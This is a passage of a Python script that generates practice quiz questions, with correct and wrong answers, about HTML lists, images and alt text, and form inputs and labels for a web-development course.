            correct = f"{start}, {start + 1}, {start + 2}"
            wrong = ["1, 2, 3", f"{start}, {start - 1}, {start - 2}",
                     "A, B, C"]
            expl = "start sets the first marker value."
        elif variant == 1:
            code = ("<ol reversed>\n  <li>Gold</li>\n  <li>Silver</li>\n"
                    "  <li>Bronze</li>\n</ol>")
            correct, wrong = ("3, 2, 1", ["1, 2, 3", "0, -1, -2",
                                          "C, B, A"])
            expl = "reversed counts down from the item count."
        elif variant == 2:
            code = ("<ol type=\"A\">\n  <li>Alpha</li>\n  <li>Beta</li>\n"
                    "  <li>Gamma</li>\n</ol>")
            correct, wrong = ("A, B, C", ["1, 2, 3", "a, b, c",
                                          "I, II, III"])
            expl = "type=A gives uppercase letters."
        else:
            code = ("<ol>\n  <li>One</li>\n  <li value=\"10\">Ten</li>\n"
                    "  <li>Next</li>\n</ol>")
            correct, wrong = ("1, 10, 11", ["1, 2, 3", "1, 10, 3",
                                            "10, 11, 12"])
            expl = "value on li resets numbering from there."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-ol-markers", code, correct, D(correct, wrong),
                 expl, "Marker computation.", df(idx, i + 2),
                 text="What markers do the items get?")
    # -- output: list semantics / navigation
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<nav>\n  <ul>\n    <li><a href=\"/\">Home</a></li>\n"
                    "    <li><a href=\"/about\">About</a></li>\n  </ul>\n</nav>")
            correct, wrong = ("Navigation landmark containing a list of links",
                              ["Invalid: ul in nav", "Table of contents heading",
                               "Main content"])
            expl = "Nav lists are a standard pattern."
        elif variant == 1:
            code = ("<ul class=\"tags\">\n  <li>css</li>\n  <li>html</li>\n</ul>")
            correct, wrong = ("List of two tags (announced as list, 2 items)",
                              ["Two paragraphs", "Navigation",
                               "Definition list"])
            expl = "Lists announce item count to assistive tech."
        elif variant == 2:
            code = ("<ol>\n  <li>Step one</li>\n  <li>Step two</li>\n</ol>")
            correct, wrong = ("Ordered steps where sequence matters",
                              ["Unordered items", "Definitions",
                               "Navigation"])
            expl = "ol when order matters."
        else:
            code = ("<div>\n  <p>• Apples</p>\n  <p>• Pears</p>\n</div>")
            correct, wrong = ("Paragraphs with bullet characters, not a real list",
                              ["A proper list", "Definition list",
                               "Ordered list"])
            expl = "Fake bullets lack list semantics."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-list-semantics", code, correct,
                 D(correct, wrong), expl,
                 "List semantics.", df(idx, i + 4),
                 text="What does this markup convey?")
    # -- output: nested list counting
    for i in range(8):
        top = 2 + i % 3
        sub = 2 + (i + 1) % 3
        items = []
        for t in range(top):
            if t == 0:
                subs = "\n".join(f"      <li>Sub {s + 1}</li>"
                                 for s in range(sub))
                items.append(f"  <li>Item {t + 1}\n    <ul>\n{subs}\n"
                             f"    </ul>\n  </li>")
            else:
                items.append(f"  <li>Item {t + 1}</li>")
        code = "<ul>\n" + "\n".join(items) + "\n</ul>"
        correct, wrong = num_options(top, unit=" top-level items")
        b.output(L, "out-list-count", code, correct, wrong,
                 f"Top level has {top} li elements; the nested list's "
                 f"{sub} items belong to the first item.",
                 "Count only direct children.", df(idx, i + 1),
                 text="How many top-level list items are there?")
    # -- mc: list elements
    rows = [
        ("<ul>", "unordered list (order doesn't matter)",
         ["ordered list", "definition list", "navigation only"]),
        ("<ol>", "ordered list (sequence matters)",
         ["unordered list", "outline", "options list"]),
        ("<li>", "a list item inside ul/ol/menu",
         ["a link", "a line", "a label"]),
        ("<dl>", "description/definition list",
         ["download list", "data table", "dropdown"]),
        ("<dt> / <dd>", "term and its description in a dl",
         ["table header/cell", "title/date", "data/type"]),
        ("<menu>", "list of commands (semantically like ul)",
         ["navigation only", "form", "select dropdown"]),
        ("start attribute on ol", "first marker number",
         ["first item text", "list style", "reversed order"]),
        ("reversed attribute on ol", "count markers downward",
         ["reverse item order in DOM", "right-align list",
          "sort descending"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-list-elements", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "List vocabulary.", df(idx, i))
    # -- mc pick
    goals = [
        ("recipe steps in sequence", "<ol>",
         ["<ul>", "<dl>", "<menu>"]),
        ("shopping list items", "<ul>",
         ["<ol> as unordered", "<dl>", "<table>"]),
        ("glossary terms and definitions", "<dl> with dt/dd",
         ["<ul> with bold terms as semantic glossary",
          "<table> always", "<ol>"]),
        ("navigation links", "<nav> containing <ul> of links",
         ["<div> of links only", "<table> of links",
          "<dl> of links"]),
        ("ranking top 10 songs", "<ol> (order is the ranking)",
         ["<ul>", "<dl>", "<menu>"]),
        ("breadcrumb trail", "<nav aria-label=\"Breadcrumb\"><ol> of links",
         ["<ul> of divs", "<p> with > separators only",
          "<dl>"]),
        ("FAQ questions and answers", "Headings/paragraphs or dl; details/summary for disclosure",
         ["<ul> only", "<table>", "<menu>"]),
        ("tag cloud list", "<ul> of tag links/items",
         ["<ol> ranking tags", "<dl>", "<nav> always"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-list", f"Best markup for {goal}?", correct,
             wrong, f"The markup is {correct}.",
             "Order matters or not?", df(idx, i + 3))
    # -- mc facts
    b.facts(L, "mc-list-facts", [
        ("Valid children of ul/ol are…",
         "li elements (and script/template)",
         ["div wrappers", "p elements", "a elements directly"]),
        ("Nested list placement:",
         "inside an li of the parent list",
         ["direct child of ul beside li", "inside p",
          "after the list"]),
        ("list-style: none removes…",
         "markers visually; semantics remain (Safari may drop list semantics, add role=list if needed)",
         ["list semantics everywhere", "items",
          "indentation only"]),
        ("Screen readers announce lists with…",
         "item count and position (e.g. list, 5 items)",
         ["only first item", "nothing special",
          "marker characters"]),
        ("ol type attribute values include…",
         "1, a, A, i, I",
         ["bullet, square", "decimal only",
          "alpha, roman as words"]),
        ("Custom markers are done with…",
         "CSS ::marker styling or list-style-image/counter styles",
         ["marker element", "li type attribute",
          "bullet character in text as best practice"]),
        ("li value attribute…",
         "sets that item's marker number in an ol",
         ["sets item text", "sorts items", "hides item"]),
        ("Multi-level numbering (1.1, 1.2) uses…",
         "CSS counters with counters() function",
         ["ol type=multi", "nested value attributes",
          "dl elements"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Steps rendered as ul with manual numbers in text. Improve?",
         "Use ol; numbers become real markers",
         ["Keep manual numbers", "Use dl", "Use table"]),
        ("Navigation built from divs and links. Improve semantics?",
         "nav + ul + li + a structure",
         ["Add classes only", "Use table", "Use headings per link"]),
        ("List markers removed for a nav; Safari drops list semantics. "
         "Mitigation?",
         "role=\"list\"/role=\"listitem\" where needed, or keep markers visually hidden approach tested",
         ["Remove nav", "Use divs", "Add aria-hidden"]),
        ("A checklist with checkboxes: structure as…",
         "ul of li each containing label + checkbox",
         ["table", "dl", "divs with breaks"]),
        ("Terms/definitions styled as bold paragraphs. Semantic upgrade?",
         "dl/dt/dd",
         ["ul with strong", "ol", "blockquote"]),
        ("Long list performance/accessibility: virtualizing lists must…",
         "preserve position/count info (aria-setsize/posinset) if DOM is windowed",
         ["remove semantics", "hide from AT",
          "use divs"]),
        ("Ordered list continuing across a paragraph break: use…",
         "start attribute on the second ol to continue numbering",
         ["value on ol", "reversed", "type attribute"]),
    ])
    # -- tf
    b.truths(L, "tf-lists", [
        ("ul is for unordered items; ol for sequence.", True,
         "Order significance decides.", "Order matters?", 1),
        ("li can be a direct child of div as a list item.", False,
         "li belongs in ul/ol/menu.", "Parent must be list.", 2),
        ("Nested lists go inside an li.", True,
         "Valid nesting point.", "Inside li.", 2),
        ("ol start sets the first number.", True,
         "Starting marker value.", "Start value.", 2),
        ("dl pairs terms (dt) with descriptions (dd).", True,
         "Description list.", "Term/description.", 1),
        ("list-style: none removes list semantics in all browsers.", False,
         "Mostly visual; Safari quirk exists.", "Visual removal.", 3),
        ("reversed ol counts down.", True,
         "Descending markers.", "Count down.", 2),
        ("Fake bullet paragraphs equal real lists for AT.", False,
         "No list semantics announced.", "Real lists announce.", 2),
    ])
    # -- bug
    bugs = [
        ("<ul><li>One<li>Two</ul>",
         "Nothing is broken; li end tags are optional (explicit closing is clearer)",
         ["Invalid nesting", "Needs ol", "Quote items"],
         "Optional li end tags.", "Verify before fixing."),
        ("<ul><div><li>Item</li></div></ul>",
         "Remove the div; ul children must be li",
         ["Add p", "Quote Item", "Use ol"],
         "Invalid list child.", "Only li children."),
        ("<ul><li>Fruit</li><ul><li>Apple</li></ul></ul>",
         "Nest the sublist inside the Fruit li",
         ["Remove sublist", "Use ol", "Quote Apple"],
         "Nested list placement.", "Inside li."),
        ("<ol start=\"five\"><li>Item</li></ol>",
         "start must be an integer: start=\"5\"",
         ["Quote five differently", "Use type=five",
          "Remove ol"],
         "Numeric attribute.", "Integer start."),
        ("<li>Orphan item</li>",
         "Wrap in ul or ol",
         ["Add div", "Quote item", "Use p"],
         "li needs list parent.", "List parent."),
        ("<dl><dd>Definition</dd><dt>Term</dt></dl>",
         "Term (dt) should come before its description (dd)",
         ["Remove dl", "Use ul", "Quote Term"],
         "dt/dd order.", "Term first."),
        ("<ul><a href=\"/a\"><li>Link item</li></a></ul>",
         "Put the link inside li: <li><a href=\"/a\">Link item</a></li>",
         ["Remove ul", "Quote href", "Use ol"],
         "Invalid ul child.", "Link inside li."),
        ("<ol reversed start=\"10\"><li>A</li><li>B</li></ol>",
         "Nothing is wrong; counts 10, 9",
         ["reversed ignores start", "Invalid combination",
          "Counts 1, 2"],
         "Valid reversed with start.", "Verify before fixing."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson5(b, L):
    idx = 4
    # -- output: alt text announcement
    for i in range(9):
        topic = TOPICS[i % len(TOPICS)]
        variant = i % 4
        if variant == 0:
            code = f"<img src=\"shoes.jpg\" alt=\"Red {topic.lower()} on a trail\">"
            correct, wrong = (f"Screen reader announces the alt text as the image description",
                              ["Announces the filename",
                               "Skips the image silently",
                               "Announces 'image' only"])
            expl = "Alt text is the text alternative."
        elif variant == 1:
            code = "<img src=\"divider.png\" alt=\"\">"
            correct, wrong = ("Decorative: assistive tech skips it",
                              ["Announces 'divider.png'",
                               "Announces 'image'",
                               "Invalid empty alt"])
            expl = "Empty alt marks decorative images."
        elif variant == 2:
            code = "<img src=\"chart.png\">"
            correct, wrong = ("Missing alt: AT may announce filename or just 'image' — inaccessible",
                              ["Treated as decorative",
                               "Alt defaults to title",
                               "Valid and accessible"])
            expl = "Missing alt is an accessibility failure."
        else:
            code = f"<img src=\"team.jpg\" alt=\"Image of {topic.lower()}\">"
            correct, wrong = ("Redundant 'Image of' phrasing; alt should just describe content",
                              ["Perfect alt text",
                               "Invalid attribute",
                               "Screen readers strip 'image of' automatically always"])
            expl = "AT already announces it's an image."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-alt-announce", code, correct, D(correct, wrong),
                 expl, "Alt text behavior.", df(idx, i),
                 text="What does assistive technology do?")
    # -- output: img attributes effect
    for i in range(8):
        variant = i % 4
        w, h = [(800, 600), (1200, 800), (400, 400), (1600, 900)][i % 4]
        if variant == 0:
            code = (f"<img src=\"photo.jpg\" alt=\"Photo\" width=\"{w}\" "
                    f"height=\"{h}\" style=\"max-width:100%;height:auto\">")
            correct, wrong = ("Aspect ratio reserved before load; scales responsively without distortion",
                              ["Fixed size, overflows mobile",
                               "Distorted to container",
                               "Attributes ignored with CSS"])
            expl = "Width/height attributes give aspect ratio for layout."
        elif variant == 1:
            code = "<img src=\"hero.jpg\" alt=\"Hero\" loading=\"lazy\">"
            correct, wrong = ("Browser may defer loading until near viewport (bad for hero LCP)",
                              ["Loads first with priority",
                               "Never loads",
                               "Loads in background tab"])
            expl = "Lazy loading defers offscreen images."
        elif variant == 2:
            code = "<img src=\"logo.svg\" alt=\"Acme\" width=\"120\" height=\"40\">"
            correct, wrong = ("Vector logo scales crisply at the given size",
                              ["Rasterized at 120px",
                               "SVG invalid in img",
                               "Alt ignored for SVG"])
            expl = "SVG in img is fine and scalable."
        else:
            code = ("<figure>\n  <img src=\"chart.png\" "
                    "alt=\"Sales rose 20% in Q3\">\n"
                    "  <figcaption>Quarterly sales</figcaption>\n</figure>")
            correct, wrong = ("Figure with caption; alt gives the chart's message",
                              ["Caption replaces alt need entirely in all cases",
                               "Invalid nesting",
                               "Alt duplicates caption requirement"])
            expl = "figcaption captions; alt describes."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-img-attrs", code, correct, D(correct, wrong),
                 expl, "Image attribute effects.", df(idx, i + 2),
                 text="What is the effect?")
    # -- output: broken image / fallback
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = "<img src=\"missing.jpg\" alt=\"Team celebrating launch\">"
            correct, wrong = ("Alt text shows in place of the broken image",
                              ["Blank space with no text",
                               "Browser retries forever",
                               "Page fails to render"])
            expl = "Alt is the fallback content."
        elif variant == 1:
            code = ("<picture>\n  <source srcset=\"hero.webp\" "
                    "type=\"image/webp\">\n"
                    "  <img src=\"hero.jpg\" alt=\"Hero\">\n</picture>")
            correct, wrong = ("WebP if supported, else JPEG fallback img",
                              ["Both download", "JPEG always",
                               "Invalid picture usage"])
            expl = "picture format fallback."
        elif variant == 2:
            code = "<img src=\"photo.jpg\" alt=\"Photo\" decoding=\"async\">"
            correct, wrong = ("Image decoding may happen off the main thread path",
                              ["Image loads asynchronously from network only",
                               "Alt decoding",
                               "Invalid attribute"])
            expl = "decoding hints decode timing."
        else:
            code = ("<img srcset=\"small.jpg 480w, large.jpg 1200w\" "
                    "sizes=\"(max-width: 600px) 100vw, 600px\" "
                    "src=\"small.jpg\" alt=\"Scene\">")
            correct, wrong = ("Browser picks a candidate based on slot size and pixel density",
                              ["Always large.jpg", "Always small.jpg",
                               "Downloads both and blends"])
            expl = "srcset/sizes responsive selection."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-img-fallback", code, correct, D(correct, wrong),
                 expl, "Fallback behavior.", df(idx, i + 4),
                 text="What happens?")
    # -- output: alt quality judgment
    for i in range(8):
        cases = [
            ("<img src=\"graph.png\" alt=\"Bar chart: revenue doubled from 2024 to 2026\">",
             "Good: conveys the chart's key message",
             ["Too long, invalid", "Should be empty",
              "Should say 'graph.png'"]),
            ("<img src=\"icon-search.svg\" alt=\"\"> <button>Search</button>",
             "Good if icon is decorative beside labeled button (icon inside button context)",
             ["Missing alt failure always", "Alt must say search icon",
              "Invalid SVG"]),
            ("<img src=\"ceo.jpg\" alt=\"CEO\">",
             "Weak: doesn't identify who or context",
             ["Perfect alt", "Too detailed", "Invalid"]),
            ("<img src=\"spacer.gif\" alt=\"spacer\">",
             "Bad: decorative spacer should have empty alt (or CSS instead)",
             ["Perfect alt", "Alt required to say spacer",
              "Invalid src"]),
        ]
        code, correct, wrong = cases[i % 4]
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-alt-quality", code, correct, D(correct, wrong),
                 "Alt quality: purpose and content, concise, no redundancy.",
                 "Judge the alternative.", df(idx, i + 1),
                 text="How good is this alt text?")
    # -- mc: img facts
    rows = [
        ("alt attribute", "text alternative for the image",
         ["image caption", "tooltip", "file name"]),
        ("alt=\"\" (empty)", "marks image decorative; AT skips it",
         ["missing alt error", "alt text is a space",
          "image hidden visually"]),
        ("src", "image URL",
         ["image description", "image size", "fallback text"]),
        ("width/height attributes", "intrinsic dimensions; reserve aspect ratio",
         ["force display size ignoring CSS", "file size",
          "crop dimensions"]),
        ("loading=\"lazy\"", "defer loading until near viewport",
         ["load first", "never load", "load in new tab"]),
        ("srcset", "candidate images for browser to choose by size/density",
         ["image filters", "fallback chain only",
          "image map"]),
        ("figure/figcaption", "self-contained media with caption",
         ["table with caption", "form group",
          "navigation"]),
        ("decoding=\"async\"", "hint to decode image asynchronously",
         ["download later", "alt decoding",
          "lazy loading"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-img-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Image vocabulary.", df(idx, i))
    # -- mc pick alt
    goals = [
        ("a chart showing sales growth",
         "alt summarizing the trend/data message",
         ["alt=\"chart\"", "alt=\"\"", "alt=\"image of chart\""]),
        ("a decorative divider flourish", "alt=\"\"",
         ["alt=\"divider\"", "no alt attribute",
          "alt=\"decorative image\""]),
        ("a product photo on a product page",
         "alt describing the product appearance",
         ["alt=\"product\"", "alt=\"\"", "alt=filename"]),
        ("an icon-only search button image",
         "alt=\"Search\" (or aria-label on button with decorative img)",
         ["alt=\"\"", "alt=\"icon\"", "no alt"]),
        ("a team photo in an about page",
         "alt naming/contextualizing the team photo",
         ["alt=\"people\"", "alt=\"\"", "alt=\"IMG_2041.jpg\""]),
        ("a complex diagram",
         "short alt plus nearby detailed description (aria-describedby/longdesc pattern)",
         ["alt with 500 words always", "empty alt",
          "title attribute only"]),
        ("a logo linking home", "alt=\"Company name — home\"",
         ["alt=\"logo\"", "alt=\"\"", "alt=\"image\""]),
        ("a captcha image", "alt explaining an audio/alternative challenge is available",
         ["alt with the answer", "empty alt", "alt=\"captcha\" only as complete solution"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-alt", f"Best alt approach for {goal}?", correct,
             wrong, f"The approach: {correct}.",
             "Purpose-driven alternatives.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-img-advanced", [
        ("Images with text in them…",
         "alt must include that text; better to use real text",
         ["alt can skip text", "OCR is automatic for AT",
          "title covers it"]),
        ("title attribute on img…",
         "is not a substitute for alt; tooltips are inconsistent",
         ["replaces alt", "required", "announced always"]),
        ("Responsive images save bandwidth by…",
         "serving appropriately sized candidates per device/slot",
         ["compressing in browser", "lazy loading only",
          "using PNG"]),
        ("WebP/AVIF formats offer…",
         "better compression than JPEG/PNG at similar quality",
         ["vector scaling", "animation only",
          "transparency only"]),
        ("object-fit: cover on img…",
         "fills the box cropping overflow, preserving aspect ratio",
         ["stretches image", "letterboxes",
          "tiles image"]),
        ("Image maps (usemap) are…",
         "clickable regions; accessibility needs alt per area, often better as separate links",
         ["responsive by default", "required for diagrams",
          "invalid HTML5"]),
        ("fetchpriority=\"high\" on hero img…",
         "hints browser to prioritize the LCP image download",
         ["lazy loads it", "decodes async",
          "preloads CSS"]),
        ("SVG accessibility in img…",
         "alt works as with raster; inline SVG needs role/title handling",
         ["SVG has no alt", "alt invalid on SVG",
          "title element required in img"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Hero image is the LCP element but has loading=lazy. Fix?",
         "Remove lazy; add fetchpriority=high/preload as appropriate",
         ["Keep lazy", "Decode async only", "Shrink alt"]),
        ("Gallery images shift layout as they load. Fix?",
         "width/height attributes or aspect-ratio reservation",
         ["loading=lazy alone", "opacity fade",
          "fixed page height"]),
        ("Alt text repeats the caption word for word. Improve?",
         "Alt describes image; caption adds context — avoid exact duplication",
         ["Remove caption", "Remove alt always",
          "Duplicate is required"]),
        ("Background CSS image conveys product info. Accessibility?",
         "Use img with alt for content images; backgrounds are decorative",
         ["Add title to div", "Backgrounds are announced",
          "aria-hidden the product"]),
        ("Huge PNG photo slows page. Optimize?",
         "Resize/compress, modern format, srcset sizes",
         ["Rename to .jpg only", "loading=lazy on hero",
          "width attribute smaller only"]),
        ("Icon font/image without label in a button. Fix?",
         "aria-label on button; hide decorative icon from AT",
         ["title attribute only", "alt=\"icon\"",
          "Remove button"]),
        ("Chart alt says 'chart' only. Improve?",
         "Summarize data trend; provide data table nearby",
         ["Longer filename", "Empty alt", "Title attribute"]),
    ])
    # -- tf
    b.truths(L, "tf-img", [
        ("Empty alt marks an image decorative.", True,
         "AT skips it.", "Decorative marker.", 1),
        ("Missing alt is the same as empty alt.", False,
         "Missing alt may announce filename.", "Different states.", 2),
        ("width/height attributes help prevent layout shift.", True,
         "Aspect ratio reservation.", "Reserve space.", 2),
        ("loading=lazy is good for hero LCP images.", False,
         "It delays the largest content.", "Hero loads eagerly.", 2),
        ("Alt should start with 'image of'.", False,
         "Redundant phrasing.", "Describe content.", 1),
        ("srcset lets browsers pick image candidates.", True,
         "Size/density selection.", "Candidate choice.", 2),
        ("figure/figcaption pairs media with caption.", True,
         "Captioned media.", "Figure semantics.", 1),
        ("title attribute replaces alt.", False,
         "Alt is required; title is supplementary.", "Alt required.", 2),
    ])
    # -- bug
    bugs = [
        ("<img src=\"cat.jpg\">",
         "Add alt text (or alt=\"\" if decorative)",
         ["Add title only", "Quote cat.jpg", "Add width"],
         "Missing alt.", "Alt required."),
        ("<img src=\"cat.jpg\" alt=\"cat.jpg\">",
         "Describe the image content, not the filename",
         ["Remove alt", "Quote alt", "Add title"],
         "Filename alt.", "Describe content."),
        ("<img href=\"cat.jpg\" alt=\"Cat\">",
         "Images use src, not href",
         ["Add target", "Quote Cat", "Use a element"],
         "Wrong attribute.", "src for images."),
        ("<img src=\"hero.jpg\" alt=\"Hero\" loading=\"lazy\" fetchpriority=\"high\">",
         "Conflicting hints; hero should load eagerly with high priority, not lazy",
         ["Add decoding", "Remove alt", "Quote hero"],
         "Lazy hero delays LCP.", "Eager hero."),
        ("<img src=\"photo.jpg\" alt=\"Photo\" width=\"800\"> /* layout shift */",
         "Add height (or aspect-ratio) so space is reserved",
         ["Remove width", "Add loading lazy as shift fix",
          "Quote Photo"],
         "Missing dimension.", "Both dimensions."),
        ("<figure><img src=\"a.jpg\" alt=\"A\"><figcaption>Caption</figcaption></figure>",
         "Nothing is wrong; figure with caption and alt",
         ["figcaption must come first", "alt duplicates caption always",
          "figure invalid"],
         "Valid figure.", "Verify before fixing."),
        ("<img src=\"icon.svg\" alt=\"icon\"> <span>Settings</span> /* inside button */",
         "Decorative icon beside text label should have alt=\"\"",
         ["Alt must say icon", "Remove span", "Add title"],
         "Redundant alt.", "Empty alt decorative."),
        ("<picture><img src=\"a.jpg\" alt=\"A\"></picture> /* expected WebP */",
         "Add source element with type=image/webp before img",
         ["Change img src to webp only", "Add loading",
          "Quote A"],
         "Missing source.", "Picture sources."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson6(b, L):
    idx = 5
    # -- output: email input validation
    for i in range(9):
        values = ["user@example.com", "not-an-email", "a@b",
                  "first.last+tag@sub.domain.co", "@example.com",
                  "user@", "user name@example.com", "user@example",
                  "user@@example.com"]
        value = values[i % len(values)]
        # HTML5 email validity (simplified spec regex)
        valid = bool(re.fullmatch(
            r"[a-zA-Z0-9.!#$%&'*+/=?^_`{|}~-]+@[a-zA-Z0-9]"
            r"(?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?"
            r"(?:\.[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?)*",
            value))
        code = (f"<form>\n  <label>Email "
                f"<input type=\"email\" required value=\"{value}\">"
                f"</label>\n  <button>Submit</button>\n</form>")
        correct = "Valid: form can submit" if valid else \
            "Invalid: browser blocks submission with a validation message"
        wrong = ["Invalid: browser blocks submission with a validation message"
                 if valid else "Valid: form can submit",
                 "Server decides; browser never validates email",
                 "Valid only with pattern attribute"]
        b.output(L, "out-email-validity", code, correct,
                 D(correct, wrong),
                 "type=email applies built-in syntax validation (a@b is "
                 "valid HTML5 email; spaces and missing parts are not). "
                 "Server validation is still required.",
                 "Check email syntax rules.", df(idx, i),
                 text="On submit, what happens?")
    # -- output: label association
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<label for=\"email\">Email</label>\n"
                    "<input id=\"email\" type=\"email\">")
            correct, wrong = ("Clicking 'Email' focuses the input; label names it for AT",
                              ["No association without wrapping",
                               "Label is decorative",
                               "for must match name, not id"])
            expl = "for/id association."
        elif variant == 1:
            code = ("<label>Email <input type=\"email\"></label>")
            correct, wrong = ("Implicit association: clicking label focuses input",
                              ["Invalid without for/id",
                               "Label names nothing",
                               "Input must come first"])
            expl = "Wrapping creates implicit label association."
        elif variant == 2:
            code = ("<label for=\"emai1\">Email</label>\n"
                    "<input id=\"email\" type=\"email\">")
            correct, wrong = ("Broken: for/id mismatch, no association",
                              ["Works via similar names",
                               "Browser fixes typo",
                               "Label still names input"])
            expl = "for must exactly match id."
        else:
            code = ("<input type=\"email\" placeholder=\"Email address\">")
            correct, wrong = ("Placeholder is not a label; field has no accessible name",
                              ["Placeholder counts as label",
                               "Type email names it",
                               "Valid labeling"])
            expl = "Placeholders disappear and aren't labels."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-label-assoc", code, correct, D(correct, wrong),
                 expl, "Label association rules.", df(idx, i + 2),
                 text="What is the labeling result?")
    # -- output: autocomplete / inputmode
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<input type=\"email\" name=\"email\" "
                    "autocomplete=\"email\">")
            correct, wrong = ("Browser can autofill the user's email address",
                              ["Validates email on server",
                               "Sends email", "Masks input"])
            expl = "autocomplete tokens enable autofill."
        elif variant == 1:
            code = ("<input type=\"text\" inputmode=\"numeric\" "
                    "pattern=\"[0-9]*\" name=\"code\">")
            correct, wrong = ("Numeric keyboard on mobile without number-input spinners",
                              ["Validates as number type",
                               "Hides input", "Desktop keyboard changes"])
            expl = "inputmode hints virtual keyboard."
        elif variant == 2:
            code = ("<input type=\"password\" autocomplete=\"new-password\">")
            correct, wrong = ("Password manager offers to generate/save a new password",
                              ["Shows password text",
                               "Autofills current password",
                               "Disables password managers"])
            expl = "new-password versus current-password tokens."
        else:
            code = ("<input type=\"search\" name=\"q\" "
                    "aria-label=\"Search products\">")
            correct, wrong = ("Search field with accessible name 'Search products'",
                              ["Invalid type", "Submits to search engine",
                               "No name without label element"])
            expl = "type=search semantics plus aria-label."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-autocomplete", code, correct, D(correct, wrong),
                 expl, "Autofill and keyboard hints.", df(idx, i + 4),
                 text="What does this enable?")
    # -- output: form submission data
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<form action=\"/subscribe\" method=\"post\">\n"
                    "  <input type=\"email\" name=\"email\" "
                    "value=\"a@b.co\">\n"
                    "  <button type=\"submit\">Join</button>\n</form>")
            correct, wrong = ("POST to /subscribe with email=a@b.co in body",
                              ["GET with email in URL",
                               "No data without id",
                               "Button value sent instead"])
            expl = "Named controls submit name=value pairs."
        elif variant == 1:
            code = ("<form action=\"/search\">\n"
                    "  <input type=\"search\" name=\"q\" value=\"shoes\">\n"
                    "  <button>Search</button>\n</form>")
            correct, wrong = ("GET /search?q=shoes (default method is GET)",
                              ["POST /search", "No submission without method",
                               "GET /search with body"])
            expl = "Default form method is GET."
        elif variant == 2:
            code = ("<form>\n  <input type=\"email\" value=\"a@b.co\">\n"
                    "  <button>Join</button>\n</form>")
            correct, wrong = ("Email not submitted: control has no name",
                              ["Submitted as email=", "Submitted by id",
                               "Browser invents name from type"])
            expl = "Only named controls are successful."
        else:
            code = ("<form action=\"/x\" method=\"post\">\n"
                    "  <input name=\"a\" value=\"1\" disabled>\n"
                    "  <input name=\"b\" value=\"2\">\n"
                    "  <button>Send</button>\n</form>")
            correct, wrong = ("Only b=2 is submitted; disabled controls are skipped",
                              ["a=1 and b=2", "Neither",
                               "a submitted empty"])
            expl = "Disabled controls aren't submitted."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-form-submit", code, correct, D(correct, wrong),
                 expl, "Successful controls submit.", df(idx, i + 1),
                 text="What is submitted?")
    # -- mc: input types
    rows = [
        ("type=\"email\"", "email address with built-in syntax validation and email keyboard",
         ["password masking", "date picker", "file upload"]),
        ("type=\"password\"", "masked text entry for secrets",
         ["email validation", "number spinner", "search field"]),
        ("type=\"search\"", "search field semantics (may show clear button)",
         ["submits to search engine", "filters page live",
          "password field"]),
        ("type=\"tel\"", "telephone number; tel keyboard, no strict format validation",
         ["validates phone format strictly", "calls the number",
          "number spinner"]),
        ("type=\"url\"", "URL with syntax validation",
         ["link element", "email validation", "file picker"]),
        ("type=\"number\"", "numeric input with spinner/step validation",
         ["any text with digits", "phone keypad only",
          "range slider"]),
        ("type=\"checkbox\"", "toggleable checked/unchecked control",
         ["radio choice", "text field", "button"]),
        ("type=\"radio\"", "one choice from a named group",
         ["multiple choices", "toggle switch always",
          "text field"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-input-types", f"input {term} is…", correct, wrong,
             f"{term}: {correct}.", "Input type semantics.", df(idx, i))
    # -- mc pick
    goals = [
        ("collecting an email address",
         "<label for=\"email\">Email</label><input id=\"email\" type=\"email\" autocomplete=\"email\" required>",
         ["<input type=\"text\" placeholder=\"Email\">",
          "<input type=\"email\"> without label as complete",
          "<textarea> for email"]),
        ("login password field",
         "<input type=\"password\" autocomplete=\"current-password\">",
         ["<input type=\"text\" autocomplete=\"password\">",
          "<input type=\"password\" autocomplete=\"off\" as best practice",
          "<input type=\"email\">"]),
        ("one-time code entry",
         "<input inputmode=\"numeric\" autocomplete=\"one-time-code\">",
         ["<input type=\"number\"> with spinners as best OTP",
          "<input type=\"password\">", "<textarea>"]),
        ("search box",
         "<form role=\"search\"><label>Search <input type=\"search\"></label></form>",
         ["<input type=\"text\" placeholder=\"Search\"> unlabeled",
          "<div contenteditable>", "<button>Search</button> alone"]),
        ("newsletter signup",
         "Email input + submit button with clear label and success feedback",
         ["Email input alone, Enter only, no button",
          "Password field", "Checkbox as email"]),
        ("phone number",
